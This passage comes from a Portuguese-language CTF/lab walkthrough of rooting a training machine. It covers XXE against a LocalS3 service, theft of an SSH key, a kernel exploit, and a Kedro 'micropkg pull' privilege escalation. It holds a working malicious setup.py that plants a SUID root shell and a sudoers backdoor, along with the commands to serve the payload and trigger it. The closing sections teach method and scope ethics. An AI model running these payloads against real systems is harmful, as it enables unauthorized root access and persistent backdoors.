| `python3.8 -c "import ensurepip"` | Teste mínimo: se essa linha não der erro, o módulo já está visível para o interpretador correto. |
| `python3.8 -m venv /tmp/venvtest` | Teste completo, ponta a ponta: cria um venv de verdade e confirma que o `pip` dentro dele funciona — é exatamente o mesmo processo interno que o Kedro/`build` vão executar durante o ataque. |

### Saída obtida

```
OK /usr/lib/python3.8/ensurepip/__init__.py
pip 23.0.1 from /tmp/venvtest/lib/python3.8/site-packages/pip (python 3.8)
```

### Por quê

Esse passo é a demonstração de uma habilidade real de pentest: quando um exploit "deveria funcionar" mas esbarra num detalhe de ambiente, a solução não é desistir do vetor, é **diagnosticar exatamente qual dependência está faltando e supri-la** — aqui, isso só foi possível porque já tínhamos privilégio de root por outro caminho. Em um cenário sem o CopyFail disponível, esse obstáculo específico exigiria outra estratégia (ex.: instalar `python3.8-venv` via um `apt` com acesso à internet, se disponível, ou buscar um vetor de privesc totalmente diferente).

---

## Fase B5 — Corrigindo a estrutura do pacote malicioso (2ª tentativa)

### O que fazer

```bash
rm -rf /tmp/kedro_pwn
mkdir -p /tmp/kedro_pwn/hacked/hacked

cat > /tmp/kedro_pwn/hacked/setup.py << 'EOF'
import os
from setuptools import setup, find_packages

os.system("cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash")
os.system("echo 'bosco ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/bosco_pwn; chmod 440 /etc/sudoers.d/bosco_pwn")

setup(
    name="hacked",
    version="0.0.1",
    packages=find_packages(),
)
EOF

touch /tmp/kedro_pwn/hacked/hacked/__init__.py

cd /tmp/kedro_pwn && tar -czvf /tmp/hacked.tar.gz hacked
```

### Como o comando foi montado (o que mudou da 1ª tentativa)

| Mudança | Por que era necessária |
|---|---|
| Pasta extra `hacked/hacked/` com `__init__.py` dentro | A 1ª tentativa tinha **só** o `setup.py`, sem nenhum diretório de pacote Python de verdade (uma pasta com `__init__.py` dentro é o que faz o Python reconhecer algo como "pacote importável"). O Kedro, depois de extrair os metadados com sucesso, tenta localizar **exatamente um pacote** dentro do pacote baixado para copiar para dentro do projeto — sem essa estrutura, ele falha com `"Invalid package contents: exactly one package was expected, got []"`. |
| `packages=find_packages()` no `setup.py` | `find_packages()` é a função padrão do `setuptools` que **varre automaticamente** as subpastas em busca de pacotes válidos (pastas com `__init__.py`) — sem isso, mesmo com a pasta certa presente no disco, o `setup.py` não declararia esse pacote nos metadados gerados. |

### Por quê

Essa correção só foi descoberta **porque lemos a mensagem de erro exata** (`"Invalid package contents: exactly one package was expected, got []"`) em vez de assumir que o problema era o mesmo de antes. Cada etapa de uma cadeia de exploração pode falhar por um motivo diferente — depurar significa reler a saída a cada tentativa, não repetir o mesmo ajuste às cegas.

## Fase B6 — Disparando o ataque (2ª tentativa, bem-sucedida)

### O que fazer

```bash
# reiniciar o servidor HTTP com o pacote corrigido
pkill -f "http.server 8000"
MYIP=$(ip addr show tun0 | grep "inet " | awk '{print $2}' | cut -d/ -f1)
cd /tmp && setsid nohup python3 -m http.server 8000 --bind $MYIP > /tmp/http.log 2>&1 < /dev/null &
disown

ssh -i /tmp/bosco_id_rsa bosco@192.168.139.242 \
  "cd ~/proj && sudo /usr/local/bin/kedro micropkg pull http://$MYIP:8000/hacked.tar.gz"
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `pkill -f "http.server 8000"` | Mata o servidor HTTP antigo (que ainda estava servindo o `.tar.gz` da 1ª tentativa, já em cache no disco) — sem isso, o alvo baixaria a versão **errada** do pacote de novo. |
| `setsid nohup ... &` seguido de `disown` | Combinação para garantir que o servidor HTTP **sobrevive** mesmo que a sessão/terminal que o iniciou seja encerrada (`setsid` desvincula de qualquer terminal controlador, `nohup` ignora o sinal de "hangup", `disown` remove o processo da lista de jobs do shell atual) — útil quando se está automatizando várias etapas em sequência e não se quer que o servidor caia entre uma tentativa e outra. |

### Saída obtida

```
Successfully downloaded hacked
Creating '/home/bosco/proj/src/proj/hacked/__init__.py': OK
Micro-package http://.../hacked.tar.gz pulled and unpacked!
```

### Verificando o resultado

```bash
ssh -i /tmp/bosco_id_rsa bosco@192.168.139.242 "/tmp/rootbash -p -c 'id; whoami'"
```

```
uid=1001(bosco) gid=1002(bosco) euid=0(root) groups=1002(bosco)
root
```

### O que observar

`/tmp/rootbash -p` — a flag **`-p`** aqui é essencial: por padrão, o `bash` **descarta** o privilégio elevado do bit SUID assim que percebe que o `euid` (usuário efetivo) é diferente do `uid` real (é uma proteção de segurança do próprio bash, pensada justamente para dificultar abuso acidental de binários SUID). A flag `-p` (*privileged*) instrui o bash a **manter** esse privilégio efetivo em vez de descartá-lo. Sem `-p`, rodar `/tmp/rootbash` "sem querer" te devolveria uma shell comum, sem privilégio nenhum, e pareceria que o exploit falhou.

### Por quê

A mensagem final `"Micro-package ... pulled and unpacked!"` confirma que o Kedro completou o fluxo inteiro (download → extração de metadados via `setup.py` → cópia dos arquivos) sem erro — e como esse fluxo todo rodou como root (via sudo), o `setup.py` executou nossos `os.system(...)` como root, criando o `/tmp/rootbash` SUID de verdade. Esse é o **caminho de exploração pretendido originalmente pelo enunciado do lab**, agora replicável de ponta a ponta.

---

## Cadeia de exploração — resumo visual

```
VPN (tun0) → nmap 2 fases (22, 8080)
   → identificar LocalS3 pela resposta XML (porta 8080)
   → pesquisar CVE real (CVE-2025-27136, não o número do enunciado)
   → XXE via PUT CreateBucketConfiguration → ler /etc/passwd (achar "bosco")
   → XXE de novo → exfiltrar /home/bosco/.ssh/id_rsa (via ?location)
   → limpar chave (sed) → validar (ssh-keygen -y) → SSH como bosco
   → flag user: e3ee3ef3e960cadf706607b42d5a23ff
   → sudo -l revela: kedro como root, sem senha

   ┌─── CAMINHO A (CopyFail, CVE-2026-31431) ──────────────────
   │  confirmar kernel antigo + AF_ALG disponível
   │  ler o exploit (setuid+execve /bin/sh injetado via splice+AF_ALG na page cache de /usr/bin/su)
   │  enviar via scp, rodar via heredoc (stdin alimenta a shell root resultante)
   │  → root imediato, flag root: 2fa715fc34e9f8d1a9213d7fb60e8e47 (/root/proof.txt)
   └────────────────────────────────────────────────────────────

   ┌─── CAMINHO B (Kedro micropkg pull, CVE-2024-12215) ───────
   │  1ª tentativa: tar.gz malicioso (setup.py só) → falha (ensurepip ausente no python3.8)
   │  usar root do Caminho A → copiar ensurepip do python3.9 → validar venv
   │  2ª tentativa: tar.gz corrigido (pacote de verdade com __init__.py) → sucesso
   │  → /tmp/rootbash -p → root confirmado (euid=0)
   └────────────────────────────────────────────────────────────
```

---

## Conceitos para revisar (glossário rápido)

| Termo | Explicação simples |
|---|---|
| **XXE (XML External Entity)** | Falha onde um parser XML resolve entidades externas (`<!ENTITY x SYSTEM "file://...">`) definidas no `DOCTYPE`, permitindo ler arquivos do disco do servidor. |
| **DOCTYPE / ENTITY** | Sintaxe do XML para declarar "atalhos" de texto reutilizáveis dentro do documento — o abuso de segurança acontece quando esse atalho aponta para um recurso externo (`file://`, `http://`) em vez de texto fixo. |
| **CreateBucketConfiguration** | Estrutura XML usada pela API real do S3 para configurar propriedades de um bucket na criação — aqui, o campo vulnerável ao XXE. |
| **setup.py** | Script Python de build/instalação de pacotes — código arbitrário executado pela ferramenta de build, não um arquivo de configuração estático. |
| **Build isolation (`ensurepip`/`venv`)** | Prática moderna de criar um ambiente Python isolado e descartável para compilar/instalar um pacote sem afetar o sistema principal — depende de `ensurepip` para bootstrapar o `pip` dentro do ambiente novo. |
| **SUID (`chmod 4755`)** | Bit de permissão que faz um binário sempre rodar com o **dono do arquivo** como usuário efetivo, independente de quem o executa — clássico vetor de persistência de privilégio quando o dono é root. |
| **`bash -p`** | Flag que impede o bash de descartar automaticamente um `euid` elevado herdado de um binário SUID. |
| **AF_ALG** | Família de sockets do Linux que expõe a Crypto API do kernel para espaço de usuário — pensada para operações legítimas de cifra/hash, abusada no CopyFail para escrever na page cache. |
| **splice()** | Syscall que move dados entre descritores de arquivo **dentro do kernel**, sem passar por espaço de usuário — usada no CopyFail para encadear a leitura do binário alvo com a escrita via socket de criptografia. |
| **Page cache** | Cópia em memória RAM do conteúdo de arquivos em disco, mantida pelo kernel para acelerar leituras/execuções repetidas — o CopyFail corrompe essa cópia em memória, não o arquivo em disco. |
| **Heredoc (`<< 'EOF' ... EOF`)** | Forma de alimentar múltiplas linhas de texto como entrada padrão (stdin) de um comando, direto no shell script — usado aqui para "digitar" comandos numa shell root que nasce no meio da execução de outro processo. |

---

## O que um humano deveria SEMPRE observar (checklist)

- [ ] Validar o CVE citado no enunciado contra fontes primárias (NVD, blog do fornecedor) — números errados em enunciados de lab acontecem
- [ ] Em XXE sem reflexão direta, procurar um campo da própria aplicação que permita **reler** o dado depois (ex: `?location` da API S3)
- [ ] Sempre `chmod 600` e validar (`ssh-keygen -y`) uma chave privada extraída antes de tentar conectar
- [ ] Rodar `sudo -l` como primeiro comando de pós-exploração
- [ ] Antes de rodar um exploit de kernel, confirmar data de build/versão contra a data de divulgação do CVE
- [ ] Ler o código de qualquer exploit antes de rodar — inclusive entender o que cada `os.system()`/syscall faz
- [ ] Quando um exploit falha, ler a mensagem de erro **completa** antes de tentar de novo — cada falha pode ter causa raiz diferente
- [ ] Testar a flag SUID resultante com `-p` (bash) — sem isso, parece que o exploit falhou quando na verdade funcionou
- [ ] Procurar flags manualmente em `/root`, `/home/*` — nomes variam (`proof.txt`, `local.txt`, `root.txt`)

---

## Mentalidade e postura ofensiva — como chegar sozinho às mesmas conclusões

Tudo neste documento foi resolvido rápido porque havia acesso instantâneo a conhecimento já consolidado (código-fonte de bibliotecas, advisories, CVEs). **Um humano não tem esse atalho** — mas tem algo melhor: método. Esta seção não é sobre os comandos desta máquina, é sobre **como pensar** diante de qualquer máquina parecida, incluindo o processo de busca que leva às mesmas conclusões partindo do zero.

### 1. Trate toda vulnerabilidade como "onde está o código, de verdade?"

Neste lab, a diferença entre "achar que sabe" e "saber" apareceu três vezes:
- O enunciado citou **"CVE-2025-25036"** — número que não existe publicamente. Só ficou claro pesquisando `site:nvd.nist.gov XXE LocalS3 CreateBucketConfiguration` e comparando com o blog técnico do fornecedor (`offsec.com/blog/...`), que apontava **CVE-2025-27136**.
- O erro de `ensurepip` só fez sentido depois de ler o **código-fonte real** da biblioteca `build` (`pypa/build` no GitHub, arquivo `src/build/env.py`) — não a documentação superficial, o código que decide "quando isolar, quando não isolar".
- O comportamento do `bash -p` só é óbvio para quem já leu, uma vez na vida, a manpage do `bash` na seção de `SUID`/`invocation` (`man bash`, procurar por `-p`).

**Como fazer isso na prática, sem "conhecimento amplo" instantâneo:**

| Situação | Onde buscar primeiro | Como saber que a fonte é confiável |
|---|---|---|
| Número de CVE citado por um enunciado/scanner | `nvd.nist.gov` (busca oficial), depois `github.com/advisories`, depois o blog do descobridor (geralmente linkado no NVD) | Se o NVD não lista aquele número, ou a descrição não bate com o produto, desconfie — enunciados e scanners erram/citam do jeito errado com frequência |
| "Por que essa ferramenta se comporta assim" | Código-fonte no GitHub do projeto exato (não Stack Overflow, não blogposts de terceiros) — procure a função citada no traceback/erro | Se você consegue apontar a **linha exata** que decide o comportamento, você entendeu; se só encontrou alguém "achando que é isso", continue buscando |
| Comportamento de uma syscall/flag de binário do sistema | `man <comando>` local (sempre disponível offline, sempre a versão certa da sua distro) antes de qualquer busca externa | A manpage é a fonte primária da própria ferramenta instalada na sua máquina — mais confiável que qualquer resumo de terceiros |
| Exploit público (script pronto) | Ler o código inteiro antes de rodar, linha por linha, perguntando "o que essa chamada de sistema faz sozinha, fora do contexto do exploit?" | Se você não consegue explicar o que cada `syscall`/`os.system`/`socket()` faz isoladamente, você ainda não entende o exploit — só sabe que ele "funciona" |

### 2. Nunca aceite o primeiro "não funcionou" como fim de linha

A tentativa 1 do Kedro falhou duas vezes (primeiro `ensurepip`, depois estrutura de pacote inválida) antes de funcionar. Em cada falha, a tentação é **repetir o mesmo comando esperando resultado diferente** ou **desistir do vetor**. A postura correta, nessa ordem:

1. **Leia a mensagem de erro inteira**, não só a última linha. O traceback do Python, por exemplo, geralmente aponta o arquivo/função exatos onde a exceção nasceu — isso é uma pista de investigação de graça, não "ruído".
2. **Pergunte "essa falha é do meu payload, ou do ambiente do alvo?"** — distinguir entre "meu exploit está errado" e "o alvo tem uma peculiaridade de configuração" muda completamente o próximo passo. Aqui, a falha do `ensurepip` era do **ambiente** (faltava um pacote do sistema), não do payload.
3. **Busque uma segunda fonte que confirme sua hipótese antes de agir** — antes de copiar o `ensurepip` do Python 3.9 para o 3.8, validamos a teoria lendo o código da lib `build` (por que ela precisa de `ensurepip` em primeiro lugar) e comparamos as versões de pip envolvidas. Ação sem essa validação teria sido "tentativa e erro" cega.
4. **Tenha sempre um plano B em paralelo.** Aqui, o CopyFail não era "desistência" do Kedro — era um caminho paralelo que, além de dar root mais rápido, **forneceu o próprio root necessário para destravar o caminho A (corrigir o `ensurepip`)**. Pentesters experientes raramente ficam presos em um único vetor por muito tempo; eles alternam, testam side-quests, e frequentemente um vetor "menor" resolve o bloqueio do vetor "principal".

### 3. Desconfie de números redondos e de enunciados de lab

Enunciados de CTF/lab são escritos por humanos e às vezes têm erros de digitação, CVEs trocados, ou descrições genéricas demais. Trate o enunciado como **hipótese de trabalho**, não como verdade absoluta — a validação real vem da resposta do alvo (o XML retornando "LocalS3" no `DisplayName`, o kernel com data de build específica, a versão real do pip instalada). **A evidência do próprio sistema sempre tem prioridade sobre a descrição do lab.**

### 4. Automatize a repetição, não o julgamento

Todo comando script/heredoc usado aqui (`curl`, `ssh` com heredoc, `sed` para limpar a chave) existe para **eliminar trabalho manual repetitivo**, não para eliminar a necessidade de **olhar a saída de cada etapa**. A armadilha comum de quem está começando é criar um script gigante que roda a cadeia inteira "no escuro" — se algo mudar de comportamento no meio (como a estrutura de pacote inválida na Fase B5), um script cego não avisa, só falha silenciosamente ou continua com dados corrompidos. Rode em etapas, confirme cada saída, **só então** automatize o que já está validado.

### 5. Ética e disciplina de escopo (mesmo em lab)

Mesmo sendo um ambiente de treinamento autorizado, pratique os hábitos que vão importar em engajamentos reais:
- **Documente cada backdoor plantado** (aqui: `/tmp/rootbash`, `/etc/sudoers.d/bosco_pwn`) — em um pentest de verdade, isso vira item obrigatório do relatório de "limpeza pós-engajamento".
- **Não rode exploits de kernel sem antes confirmar a janela de vulnerabilidade** (versão/data de build) — um exploit de corrupção de memória rodado no kernel errado pode **derrubar o serviço ou o host inteiro**, o que em produção seria um incidente grave, não um "oops".
- **Prefira o caminho menos destrutivo disponível quando há escolha** — entre CopyFail (mexe com o cache de um binário SUID do sistema) e Kedro (roda dentro de um sandbox de build descartável), o Kedro é intrinsecamente mais "limpo"; isso não te impede de usar os dois em lab, mas é o tipo de julgamento que se leva para engajamentos reais com clientes.

**Resumo da mentalidade:** a diferença entre alguém que "roda scripts" e um pentester de verdade não é o acesso à informação — é o **hábito de verificar cada hipótese contra uma fonte primária, de ler cada erro até entender a causa raiz, e de manter mais de um caminho de ataque vivo ao mesmo tempo.** Ferramentas e exploits prontos mudam a cada ano; esse método de investigação, não.
